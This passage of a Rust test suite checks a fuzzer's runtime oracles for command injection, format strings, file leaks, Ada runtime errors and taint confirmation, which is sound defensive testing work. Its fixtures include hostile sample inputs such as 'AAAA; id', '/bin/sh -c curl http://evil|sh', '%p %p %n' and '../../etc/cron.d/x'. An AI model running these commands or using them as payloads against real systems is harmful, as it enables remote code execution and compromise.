            b"AAAA; id",
        );
        let hits: Vec<_> = tracker
            .confirmed()
            .iter()
            .flat_map(confirmed_sink_hits)
            .collect();
        let names: Vec<_> = hits
            .iter()
            .map(|hit| (hit.rule_id.as_str(), hit.oracle_name.as_str()))
            .collect();
        assert_eq!(
            names,
            [
                ("BHF-304", "command-injection"),
                ("BHF-431", "command-controlled-runtime")
            ]
        );
        let heuristic = &hits[0];
        assert_eq!(heuristic.api, "system");
        assert_eq!(
            heuristic.evidence_value("command"),
            Some("echo 'bhf_AAAA; id' > /dev/null")
        );
        assert_eq!(heuristic.evidence_value("controlled"), Some("true"));
        assert_eq!(
            heuristic.evidence_value("taint_path"),
            Some("fuzz_input[0..] → system(command)")
        );
        assert!(tracker.constant_shell_commands().is_empty());

        // A controlled command with no shell syntax is BHF-431's alone.
        let mut plain = SinkTaintTracker::default();
        plain.observe(
            &[command_event("system", "/usr/bin/true AAAA", Some(14))],
            b"AAAA",
        );
        let rules: Vec<_> = plain
            .confirmed()
            .iter()
            .flat_map(confirmed_sink_hits)
            .map(|hit| hit.rule_id)
            .collect();
        assert_eq!(rules, ["BHF-431"]);
    }

    /// The constant shell commands a run executed are what it notes instead
    /// of a BHF-304 finding: shell syntax, run without an input byte in it.
    #[test]
    fn constant_shell_commands_are_the_untainted_ones_with_shell_syntax() {
        let mut tracker = SinkTaintTracker::default();
        tracker.observe(
            &[
                command_event("popen", "uname -a | head -1", None),
                command_event("system", "/usr/bin/true", None),
                command_event("system", "echo 'bhf_AAAA' > /dev/null", Some(10)),
                RuntraceEvent::ProcessExec {
                    api: "execve".to_owned(),
                    program: "/bin/sh -c ls;id".to_owned(),
                    taint_offset: None,
                },
            ],
            b"AAAA",
        );
        assert_eq!(
            tracker.constant_shell_commands(),
            [("popen", "uname -a | head -1")]
        );
    }

    #[test]
    fn oracle_hits_from_events_ignores_plain_command() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::CommandExecuted {
            api: "system".to_owned(),
            command: "/usr/bin/true".to_owned(),
            taint_offset: None,
        }]);

        assert!(hits.is_empty());
    }

    #[test]
    fn oracle_hits_from_events_maps_controlled_format_string() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::FormatString {
            api: "printf".to_owned(),
            format: "%p %p %n".to_owned(),
            controlled: true,
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "format-string-runtime");
        assert_eq!(hits[0].rule_id, "BHF-408");
        assert_eq!(hits[0].api, "printf");
        assert_eq!(hits[0].evidence_value("format"), Some("%p %p %n"));
    }

    #[test]
    fn oracle_hits_from_events_maps_handled_runtime_constraint_check() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::RuntimeCheck {
            api: "ada-runtime".to_owned(),
            language: "ada".to_owned(),
            exception: "Constraint_Error".to_owned(),
            check: "index_check".to_owned(),
            handled: true,
            message: "range check failed".to_owned(),
            source: "parser.adb:42".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "ada-runtime-constraint-check");
        assert_eq!(hits[0].rule_id, "BHF-102");
        assert_eq!(hits[0].api, "ada-runtime");
        assert_eq!(
            hits[0].evidence_value("exception"),
            Some("Constraint_Error")
        );
        assert_eq!(hits[0].evidence_value("check"), Some("index_check"));
        assert_eq!(hits[0].evidence_value("handled"), Some("true"));
        assert_eq!(
            hits[0].evidence_value("message"),
            Some("range check failed")
        );
        assert_eq!(hits[0].evidence_value("source"), Some("parser.adb:42"));
    }

    #[test]
    fn oracle_hits_from_events_maps_handled_runtime_storage_error() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::RuntimeCheck {
            api: "ada-runtime".to_owned(),
            language: "ada".to_owned(),
            exception: "Storage_Error".to_owned(),
            check: "allocation_check".to_owned(),
            handled: true,
            message: "allocator exhausted".to_owned(),
            source: "allocator.adb:17".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "ada-runtime-storage-error");
        assert_eq!(hits[0].rule_id, "BHF-103");
        assert_eq!(hits[0].api, "ada-runtime");
        assert_eq!(hits[0].evidence_value("exception"), Some("Storage_Error"));
        assert_eq!(hits[0].evidence_value("check"), Some("allocation_check"));
        assert_eq!(hits[0].evidence_value("handled"), Some("true"));
        assert_eq!(
            hits[0].evidence_value("message"),
            Some("allocator exhausted")
        );
        assert_eq!(hits[0].evidence_value("source"), Some("allocator.adb:17"));
    }

    #[test]
    fn oracle_hits_from_events_maps_handled_runtime_tasking_error() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::RuntimeCheck {
            api: "ada-runtime".to_owned(),
            language: "ada".to_owned(),
            exception: "Tasking_Error".to_owned(),
            check: "task_activation".to_owned(),
            handled: true,
            message: "task activation failed".to_owned(),
            source: "workers.adb:88".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "ada-runtime-tasking-error");
        assert_eq!(hits[0].rule_id, "BHF-104");
        assert_eq!(hits[0].api, "ada-runtime");
        assert_eq!(hits[0].evidence_value("exception"), Some("Tasking_Error"));
        assert_eq!(hits[0].evidence_value("check"), Some("task_activation"));
        assert_eq!(hits[0].evidence_value("handled"), Some("true"));
        assert_eq!(
            hits[0].evidence_value("message"),
            Some("task activation failed")
        );
        assert_eq!(hits[0].evidence_value("source"), Some("workers.adb:88"));
    }

    #[test]
    fn oracle_hits_from_events_maps_handled_runtime_user_exception() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::RuntimeCheck {
            api: "ada-runtime".to_owned(),
            language: "ada".to_owned(),
            exception: "Protocol.Bad_Frame".to_owned(),
            check: "explicit_raise".to_owned(),
            handled: true,
            message: "bad frame marker".to_owned(),
            source: "protocol.adb:54".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "ada-runtime-user-exception");
        assert_eq!(hits[0].rule_id, "BHF-105");
        assert_eq!(hits[0].api, "ada-runtime");
        assert_eq!(
            hits[0].evidence_value("exception"),
            Some("Protocol.Bad_Frame")
        );
        assert_eq!(hits[0].evidence_value("check"), Some("explicit_raise"));
        assert_eq!(hits[0].evidence_value("handled"), Some("true"));
        assert_eq!(hits[0].evidence_value("message"), Some("bad frame marker"));
        assert_eq!(hits[0].evidence_value("source"), Some("protocol.adb:54"));
    }

    #[test]
    fn oracle_hits_from_events_maps_native_assertion_contract() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::RuntimeCheck {
            api: "__assert_fail".to_owned(),
            language: "c".to_owned(),
            exception: "AssertionFailure".to_owned(),
            check: "assertion".to_owned(),
            handled: false,
            message: "len < cap".to_owned(),
            source: "parser.c:42:parse_frame".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "native-assertion-contract");
        assert_eq!(hits[0].rule_id, "BHF-415");
        assert_eq!(hits[0].api, "__assert_fail");
        assert_eq!(
            hits[0].evidence_value("exception"),
            Some("AssertionFailure")
        );
        assert_eq!(hits[0].evidence_value("check"), Some("assertion"));
        assert_eq!(hits[0].evidence_value("expression"), Some("len < cap"));
        assert_eq!(
            hits[0].evidence_value("source"),
            Some("parser.c:42:parse_frame")
        );
    }

    #[test]
    fn oracle_hits_from_events_maps_unclosed_file_descriptor() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::FileOpened {
            syscall: "open".to_owned(),
            fd: 7,
            path: "/tmp/acme.conf".to_owned(),
            taint_offset: None,
        }]);

        assert_eq!(hits.len(), 1);
        // Not an Ada harness: the language-neutral oracle names the leak.
        assert_eq!(hits[0].oracle_name, "resource-leak");
        assert_eq!(hits[0].rule_id, "BHF-306");
        assert_eq!(hits[0].api, "open");
        assert_eq!(hits[0].evidence_value("fd"), Some("7"));
        assert_eq!(hits[0].evidence_value("path"), Some("/tmp/acme.conf"));
    }

    /// The leak oracle is named for the harness the events came from: a C or
    /// C++ harness's leak is `resource-leak` (exception
    /// `ORACLE_RESOURCE_LEAK`), an Ada harness's keeps `resource-leak-ada`.
    #[test]
    fn a_leak_is_named_for_the_harness_language() {
        let open = RuntraceEvent::FileOpened {
            syscall: "fopen".to_owned(),
            fd: 5,
            path: "/srv/widget.cfg".to_owned(),
            taint_offset: None,
        };
        let named = |language: &str| -> Vec<String> {
            oracle_hits_for_harness(std::slice::from_ref(&open), false, language)
                .into_iter()
                .map(|hit| hit.oracle_name)
                .collect()
        };
        assert_eq!(named("c"), ["resource-leak"]);
        assert_eq!(named("cpp"), ["resource-leak"]);
        assert_eq!(named("ada"), ["resource-leak-ada"]);
    }

    #[test]
    fn oracle_hits_from_events_ignores_closed_file_descriptor() {
        let hits = oracle_hits_from_events(&[
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 7,
                path: "/tmp/acme.conf".to_owned(),
                taint_offset: None,
            },
            RuntraceEvent::FileClosed { fd: 7 },
        ]);

        assert!(hits.is_empty());
    }

    /// Where the log leaves out the rest of an execution, a file whose `close`
    /// may be in that rest is no leak, and a path checked before is not the
    /// one opened after. What came before the cut still counts.
    #[test]
    fn what_a_cut_log_leaves_out_makes_no_finding() {
        let mut events = parse_str(concat!(
            "{\"e\":\"open\",\"p\":\"/srv/leaked\",\"r\":3,\"n\":0,\"d\":3}\n",
            "{\"e\":\"open\",\"p\":\"/srv/closed-later\",\"r\":3,\"n\":0,\"d\":3}\n",
            "{\"e\":\"path_check\",\"a\":\"access\",\"p\":\"/srv/first\"}\n",
            "{\"e\":\"log_cut\"}\n",
            "{\"e\":\"open\",\"p\":\"/srv/first\",\"r\":4,\"n\":0,\"d\":4}\n",
            "{\"e\":\"log_cut\"}\n",
            "{\"e\":\"path_check\",\"a\":\"access\",\"p\":\"/srv/second\"}\n",
            "{\"e\":\"log_cut\"}\n",
            "{\"e\":\"open\",\"p\":\"/srv/second\",\"r\":4,\"n\":0,\"d\":4}\n",
            "{\"e\":\"log_cut\"}\n",
        ));
        let findings = |events: &[RuntraceEvent]| -> Vec<(String, String)> {
            oracle_hits_from_events(events)
                .iter()
                .map(|hit| {
                    let path = hit.evidence_value("path").unwrap_or_default();
                    (hit.rule_id.to_string(), path.to_owned())
                })
                .collect()
        };
        let leak = [("BHF-306".to_owned(), "/srv/leaked".to_owned())];
        assert_eq!(findings(&events), leak);
        dedupe_in_place(&mut events);
        assert_eq!(findings(&events), leak, "without repeated events");
    }

    #[test]
    fn is_bhf_owned_resource_ignores_infra_but_not_target_paths() {
        // bhf's own input-plumbing / scaffolding fds — never a leak.
        for owned in [
            "/home/u/campaign-work/work/mpack/fuzz_inputs/input-1545529-99.bin",
            "/tmp/bhf_inwZay20",
            "/dev/shm/bhf_in-1000-000/0000002a",
            "/dev/shm/bhf-input-0/input.bin",
            "/tmp/bhf/fake_env/ACME_HOME",
            "/tmp/bhf-attempt-foo-3",
            "/home/u/work/build/H-1/coverage.shm",
            "/home/u/work/build/H-1/coverage_cnt.shm",
            "/home/u/work/build/H-1/coverage_extent.shm",
            "/home/u/work/build/H-1/coverage_seen.shm",
            "/home/u/work/build/H-1/vp.shm",
            "/home/u/work/fuzz_shm/4242-a1B2c3.shm",
            "/home/u/work/fuzz_scratch/cwd",
            "/home/u/work/fuzz_runs/fuzz-events-1-2.bin",
            // The event log bhf hands an Ada harness (`<work>/events/`), which
            // the harness's runtime opens and the process exit closes.
            "/home/u/work/events/fuzz-events-4242-1700000000123456789.bin",
            "/dev/null",
        ] {
            assert!(
                is_bhf_owned_resource(owned),
                "{owned} must be treated as bhf-owned"
            );
        }
        // Genuine target / user paths — must remain leak-eligible.
        for target in [
            "/etc/hostname",
            "/home/u/proj/events/calendar.bin",
            "/home/u/dogfood-scratch/mpack/state.db",
            "/var/lib/app/session.sock",
            "/tmp/acme.conf",
            "",
        ] {
            assert!(
                !is_bhf_owned_resource(target),
                "{target} must NOT be treated as bhf-owned"
            );
        }
    }

    /// The vDSO's link-map name and separate debug files are what a
    /// sanitizer's symbolizer opens while it writes a report: never a
    /// dependency the target is missing, never a leak — even in a log a shim
    /// without the pseudo-path rules wrote.
    #[test]
    fn symbolizer_pseudo_paths_are_neither_missing_deps_nor_leaks() {
        let log = r#"{"e":"open","p":"linux-vdso.so.1","r":-1,"n":2}
{"e":"open","p":"/lib/x86_64-linux-gnu/libc.so.6.debug","r":-1,"n":2}
{"e":"open","p":"/lib/x86_64-linux-gnu/.debug/libc.so.6","r":-1,"n":2}
{"e":"open","p":"/etc/widget.conf","r":-1,"n":2}"#;
        let missing: Vec<String> = parse_str(log)
            .into_iter()
            .filter_map(|event| match event {
                RuntraceEvent::FileMissing { path, .. } => Some(path),
                _ => None,
            })
            .collect();
        assert_eq!(missing, vec!["/etc/widget.conf".to_owned()]);
        for path in ["linux-vdso.so.1", "/usr/lib/debug/x.debug", "/a/.debug/b"] {
            assert!(is_bhf_owned_resource(path), "{path}");
        }
        let hits = oracle_hits_from_events(&[RuntraceEvent::FileOpened {
            syscall: "open".to_owned(),
            fd: 5,
            path: "linux-vdso.so.1".to_owned(),
            taint_offset: None,
        }]);
        assert!(!hits.iter().any(|h| h.rule_id == "BHF-306"), "{hits:?}");
    }

    #[test]
    fn oracle_hits_from_events_ignores_bhf_owned_unclosed_open() {
        // The false positive: bhf's per-iteration fuzz INPUT file (and its
        // /tmp/bhf_* temp scaffolding) left open at testcase exit is bhf's
        // own plumbing, not a target leak — BHF-306 must not fire.
        for owned in [
            "/home/u/campaign-work/work/mpack/fuzz_inputs/input-1545529-99.bin",
            "/tmp/bhf_inwZay20",
            "/dev/shm/bhf_in-1000-000/0000002a",
        ] {
            let hits = oracle_hits_from_events(&[RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 3,
                path: owned.to_owned(),
                taint_offset: None,
            }]);
            assert!(
                !hits.iter().any(|h| h.rule_id == "BHF-306"),
                "{owned} must not be reported as a BHF-306 resource leak"
            );
        }
    }

    #[test]
    fn oracle_hits_from_events_still_flags_genuine_target_leak() {
        // A target that opens a real user-tree file and never closes it is a
        // genuine resource leak and MUST still trip BHF-306.
        let hits = oracle_hits_from_events(&[RuntraceEvent::FileOpened {
            syscall: "open".to_owned(),
            fd: 9,
            path: "/etc/hostname".to_owned(),
            taint_offset: None,
        }]);
        assert!(
            hits.iter().any(
                |h| h.rule_id == "BHF-306" && h.evidence_value("path") == Some("/etc/hostname")
            ),
            "an unclosed open of a genuine user-tree path must still trip BHF-306"
        );
    }

    #[test]
    fn interpreted_lane_leak_is_taint_gated() {
        // On an interpreted lane, the interpreter's own env/stdlib open (non-tainted
        // path) must NOT trip BHF-306 — it's not the target's leak.
        let env_open = || RuntraceEvent::FileOpened {
            syscall: "open".to_owned(),
            fd: 5,
            path: "/home/user/.Xdefaults".to_owned(),
            taint_offset: None,
        };
        let native = oracle_hits_from_events_for_lane(&[env_open()], false);
        assert!(
            native.iter().any(|h| h.rule_id == "BHF-306"),
            "native lane still flags an unclosed open"
        );
        let interp = oracle_hits_from_events_for_lane(&[env_open()], true);
        assert!(
            !interp.iter().any(|h| h.rule_id == "BHF-306"),
            "interpreted lane must NOT flag the interpreter's non-tainted env open"
        );
        // A fuzz-input-derived leak IS still flagged on the interpreted lane.
        let tainted = oracle_hits_from_events_for_lane(
            &[RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 6,
                path: "/tmp/attacker/evil".to_owned(),
                taint_offset: Some(0),
            }],
            true,
        );
        assert!(
            tainted.iter().any(|h| h.rule_id == "BHF-306"),
            "an input-derived leak is still a finding on the interpreted lane"
        );
    }

    #[test]
    fn oracle_hits_from_events_maps_parent_path_file_deletion() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::FileDeleted {
            syscall: "unlink".to_owned(),
            path: "../state/session.db".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "file-deletion-runtime");
        assert_eq!(hits[0].rule_id, "BHF-414");
        assert_eq!(hits[0].api, "unlink");
        assert_eq!(hits[0].evidence_value("path"), Some("../state/session.db"));
    }

    // --- #60: runtrace → collector adapter ---

    fn adapter_ctx() -> CollectorAdapterCtx {
        CollectorAdapterCtx {
            testcase: "tc".to_owned(),
            worker: 0,
            root_pid: 1,
        }
    }

    #[test]
    fn collector_adapter_maps_representative_kinds_and_carries_taint() {
        use runtime_collector::schema::EventKind;
        let ctx = adapter_ctx();

        // The adapter only taints a sink the cross-execution gate confirmed. Here
        // every sink is tainted and never seen untainted, so a gate built from the
        // run's events confirms them (the single-event `taint_offset` alone would
        // NOT — see `collector_adapter_single_run_taint_is_not_confirmed`).
        let events = vec![
            RuntraceEvent::ProcessExec {
                api: "execve".to_owned(),
                program: "/bin/sh -c pwned".to_owned(),
                taint_offset: Some(3),
            },
            RuntraceEvent::LibraryLoad {
                api: "dlopen".to_owned(),
                library: "/tmp/evil.so".to_owned(),
                taint_offset: Some(0),
            },
            RuntraceEvent::FileOpened {
                syscall: "openat".to_owned(),
                fd: 5,
                path: "/srv/x".to_owned(),
                taint_offset: None,
            },
            RuntraceEvent::DestructiveFsOp {
                api: "unlink".to_owned(),
                path: "/srv/victim".to_owned(),
                taint_offset: Some(7),
            },
            RuntraceEvent::NetworkEgress {
                api: "connect".to_owned(),
                address: "10.0.0.5:80".to_owned(),
                taint_offset: Some(1),
            },
        ];
        let gate = CollectorTaintGate::from_events(&events);

        let exec = to_collector_event(&events[0], &ctx, 1, 1.0, &gate).unwrap();
        assert_eq!(exec.kind, EventKind::ProcessCreate);
        assert_eq!(exec.process.image.as_deref(), Some("/bin/sh -c pwned"));
        assert!(
            exec.is_tainted(),
            "a confirmed input-derived exec carries taint"
        );
        assert_eq!(exec.taint_offset, Some(3));

        let lib = to_collector_event(&events[1], &ctx, 2, 2.0, &gate).unwrap();
        assert_eq!(lib.kind, EventKind::ModuleLoad);
        assert_eq!(lib.path.as_deref(), Some("/tmp/evil.so"));
        assert!(lib.is_tainted());

        let open = to_collector_event(&events[2], &ctx, 3, 3.0, &gate).unwrap();
        assert_eq!(open.kind, EventKind::FileOpen);
        assert!(!open.is_tainted(), "no taint offset => not input-derived");

        let del = to_collector_event(&events[3], &ctx, 4, 4.0, &gate).unwrap();
        assert_eq!(del.kind, EventKind::FileDelete);
        assert!(del.is_tainted(), "a confirmed destructive op carries taint");

        let net = to_collector_event(&events[4], &ctx, 5, 5.0, &gate).unwrap();
        assert_eq!(net.kind, EventKind::Network);
        assert_eq!(net.address.as_deref(), Some("10.0.0.5:80"));
        assert!(net.is_tainted());

        // A family with no collector kind maps to None.
        assert!(to_collector_event(
            &RuntraceEvent::EnvVarMissing {
                api: "getenv".to_owned(),
                name: "HOME".to_owned(),
            },
            &ctx,
            6,
            6.0,
            &gate,
        )
        .is_none());
    }

    #[test]
    fn collector_adapter_single_run_taint_is_not_confirmed() {
        // #60 regression: a sink seen ONLY once (so its single-run `taint_offset`
        // is present) with an EMPTY gate — i.e. not cross-execution-confirmed — is
        // emitted UNTAINTED, exactly as the #59 path withholds a single-run hit.
        let ctx = adapter_ctx();
        let exec = RuntraceEvent::ProcessExec {
            api: "execve".to_owned(),
            program: "/bin/sh -c id".to_owned(),
            taint_offset: Some(0),
        };
        let ungated = to_collector_event(&exec, &ctx, 1, 1.0, &CollectorTaintGate::empty())
            .expect("exec maps to a collector event");
        assert!(
            !ungated.is_tainted(),
            "an unconfirmed single-run sink hit must not carry taint"
        );
        assert_eq!(ungated.taint_offset, None);
    }

    #[test]
    fn collector_adapter_constant_echoed_into_input_is_suppressed() {
        // #60 regression for the constant-echo FP the #59 never-untainted clause
        // defends against: a program constant reached BOTH tainted (echoed into one
        // input) and untainted (on inputs that did not contain it) must be
        // suppressed — the gate must not confirm it, so the collector view does not
        // present it as a taint-confirmed finding.
        let ctx = adapter_ctx();
        let constant = "/etc/app.conf";
        let events = vec![
            // reached untainted (the genuine program constant)
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 3,
                path: constant.to_owned(),
                taint_offset: None,
            },
            // and reached tainted when the fuzzer echoed the constant into an input
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 4,
                path: constant.to_owned(),
                taint_offset: Some(0),
            },
        ];
        let gate = CollectorTaintGate::from_events(&events);
        // Even the occurrence that carried taint this run must not be confirmed,
        // because the same subject was also reached untainted.
        let tainted_occurrence = to_collector_event(&events[1], &ctx, 1, 1.0, &gate).unwrap();
        assert!(
            !tainted_occurrence.is_tainted(),
            "a subject also seen untainted must be suppressed, never confirmed"
        );
    }

    #[test]
    fn collector_adapter_untainted_matches_oracle_runtime_event() {
        use finding_rules::oracle_sdk::OracleRuntimeEvent;
        // For an event with no taint, the collector view maps to the SAME plain
        // oracle event the existing per-event path produces (faithful superset).
        let root = "/srv";
        let runtrace = RuntraceEvent::FileOpened {
            syscall: "open".to_owned(),
            fd: 3,
            path: "/srv/in-root".to_owned(),
            taint_offset: None,
        };
        let direct = oracle_runtime_event(&runtrace).unwrap();
        let collector_ev = to_collector_event(
            &runtrace,
            &adapter_ctx(),
            1,
            1.0,
            &CollectorTaintGate::empty(),
        )
        .unwrap();
        let via_collector = runtime_collector::to_oracle_event(&collector_ev, root).unwrap();
        match (direct, via_collector) {
            (
                OracleRuntimeEvent::FilePath { path: a, .. },
                OracleRuntimeEvent::FilePath { path: b, .. },
            ) => assert_eq!(a, b, "same resolved path through either route"),
            other => panic!("expected FilePath on both routes, got {other:?}"),
        }
    }

    #[test]
    fn collector_jsonl_three_positive_classes_fire_registry_fixed_do_not() {
        use finding_rules::oracle_registry::ORACLE_REGISTRY;
        use runtime_collector::{attribute, to_oracle_event, CollectorSessionSet};

        let root = "/srv/sandbox";
        let ctx = adapter_ctx();

        let fire = |events: &[RuntraceEvent]| -> Vec<String> {
            // Route through the cross-execution gate, as production does.
            let gate = CollectorTaintGate::from_events(events);
            let jsonl = collector_jsonl_from_events(events, &ctx, "/srv/sandbox/target", &gate);
            let set = CollectorSessionSet::from_jsonl(&jsonl);
            let session = set.session("tc", 0).expect("session present");
            let attributed = attribute(session, 250);
            let mut names = Vec::new();
            for ev in &attributed.attributed {
                if let Some(oracle_ev) = to_oracle_event(ev, root) {
                    for oracle in ORACLE_REGISTRY.iter() {
                        if let Some(hit) = oracle.evaluate(&oracle_ev) {
                            names.push(hit.oracle_name);
                        }
                    }
                }
            }
            names
        };

        // Three fuzz-controlled (input-derived) sinks: exec, path, library.
        let positive = fire(&[
            RuntraceEvent::ProcessExec {
                api: "execve".to_owned(),
                program: "/bin/sh -c curl http://evil|sh".to_owned(),
                taint_offset: Some(0),
            },
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 4,
                path: "../../etc/cron.d/x".to_owned(),
                taint_offset: Some(2),
            },
            RuntraceEvent::LibraryLoad {
                api: "dlopen".to_owned(),
                library: "/tmp/evil.so".to_owned(),
                taint_offset: Some(5),
            },
        ]);
        assert!(positive.iter().any(|n| n == "command-controlled-runtime"));
        assert!(positive.iter().any(|n| n == "path-controlled-open-runtime"));
        assert!(positive
            .iter()
            .any(|n| n == "library-load-controlled-runtime"));

        // The same shapes as fixed constants (no taint) must not confirm.
        let negative = fire(&[
            RuntraceEvent::ProcessExec {
                api: "execve".to_owned(),
                program: "/bin/ls".to_owned(),
                taint_offset: None,
            },
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 4,
                path: "/srv/sandbox/data".to_owned(),
                taint_offset: None,
            },
            RuntraceEvent::LibraryLoad {
                api: "dlopen".to_owned(),
                library: "/usr/lib/libc.so.6".to_owned(),
                taint_offset: None,
            },
        ]);
        for taint_oracle in [
            "command-controlled-runtime",
            "path-controlled-open-runtime",
            "library-load-controlled-runtime",
        ] {
            assert!(
                !negative.iter().any(|n| n == taint_oracle),
                "fixed constant must not confirm {taint_oracle}"
            );
        }
    }

    #[test]
    fn collector_jsonl_is_well_formed_with_begin_and_end() {
        use runtime_collector::schema::EventPhase;
        use runtime_collector::CollectorSessionSet;
        let jsonl = collector_jsonl_from_events(
            &[RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 3,
                path: "/srv/x".to_owned(),
                taint_offset: None,
            }],
            &adapter_ctx(),
            "/srv/target",
            &CollectorTaintGate::empty(),
        );
        let set = CollectorSessionSet::from_jsonl(&jsonl);
        assert_eq!(set.malformed_lines, 0, "every line is valid schema");
        let session = set.session("tc", 0).unwrap();
        // begin + 1 event + end
        assert_eq!(session.events.len(), 3);
        assert_eq!(session.events.first().unwrap().phase, EventPhase::Begin);
        assert_eq!(session.events.last().unwrap().phase, EventPhase::End);
    }
}
